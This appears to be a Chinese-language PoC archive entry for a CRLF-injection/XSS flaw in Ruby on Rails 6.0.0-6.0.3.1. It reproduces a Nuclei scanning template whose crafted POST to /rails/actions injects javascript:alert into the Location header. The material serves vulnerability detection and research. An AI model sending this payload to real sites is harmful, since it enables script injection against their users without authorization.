---
title: 'rails6-xss: Ruby on Rails - CRLF Injection and Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Ruby on Rails
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/rails/rails6-xss.yaml
biupoc_url: https://poc.biu.life/ti/dx7LCRrRGYekWZqmy9iR6QcwgRjN3r3T-8fjpK_4QXtHybgyu-Iwb_m8YmQ54Unw4fNd1O91fbwlG3cMIlh2aA0vTbicPw3irNN7R7OOpR44Hmcv2zWs
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/rails/rails6-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/rails6_xss/
- https://www.linkedin.com/posts/karthikeyan--v_rails6-xss-poc-rechargeapp-activity-7051252496249344000-AXAY
- https://github.com/projectdiscovery/nuclei-templates/issues/6573
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_solidres_xss/
---

# rails6-xss: Ruby on Rails - CRLF Injection and Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dx7LCRrRGYekWZqmy9iR6QcwgRjN3r3T-8fjpK_4QXtHybgyu-Iwb_m8YmQ54Unw4fNd1O91fbwlG3cMIlh2aA0vTbicPw3irNN7R7OOpR44Hmcv2zWs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Ruby on Rails
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruby on Rails 6.0.0-6.0.3.1 contains a CRLF issue which allows JavaScript to be injected into the response, resulting in cross-site scripting.

## PoC

```yaml
id: rails6-xss

#  XSS (6.0.0 - 6.0.3.1); Payload is location=%0djavascript:alert(1);
#  Nuclei has issues with 302 response missing a Location header thus the
#  extended payload to make Nuclei work.
#  Working poc by @Mad-robot
# /rails/actions?error=ActiveRecord::PendingMigrationError&action=Run%20pending%20migrations&location=%0Djavascript%3Aalert%28document.domain%29
info:
  name: Ruby on Rails - CRLF Injection and Cross-Site Scripting
  author: ooooooo_q,rootxharsh,iamnoooob
  severity: medium
  description: Ruby on Rails 6.0.0-6.0.3.1 contains a CRLF issue which allows JavaScript to be injected into the response, resulting in cross-site scripting.
  reference:
    - https://hackerone.com/reports/904059
  classification:
    cwe-id: CWE-79,CWE-113
  metadata:
    max-request: 1
  tags: rails,xss,crlf,hackerone,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/rails/actions?error=ActiveRecord::PendingMigrationError&action=Run%20pending%20migrations&location=%0djavascript:alert(1)//%0aaaaaa"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'javascript:alert(1)'
        part: body

      - type: status
        status:
          - 302

      - type: word
        words:
          - 'Location: aaaaa'
          - 'text/html'
        part: header
        condition: and
# digest: 490a0046304402205a47f0c34657960212cbe6abedf8c8f773ab6f4fe347fc28fb119eae001a0b8a02200c98bdb61a3a953addc8ef6f8ded60e2bf6cf139abbe046430fbaa264907777f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rails6-xss-ruby-on-rails-crlf-injection-and-cross-site-scripting.yaml`](../../pocs/2025/2025_rails6-xss-ruby-on-rails-crlf-injection-and-cross-site-scripting.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/rails/rails6-xss.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/rails6_xss/
- https://www.linkedin.com/posts/karthikeyan--v_rails6-xss-poc-rechargeapp-activity-7051252496249344000-AXAY
- https://github.com/projectdiscovery/nuclei-templates/issues/6573
- https://docs.escape.tech/documentation/platform/vulnerabilities/joomla_solidres_xss/
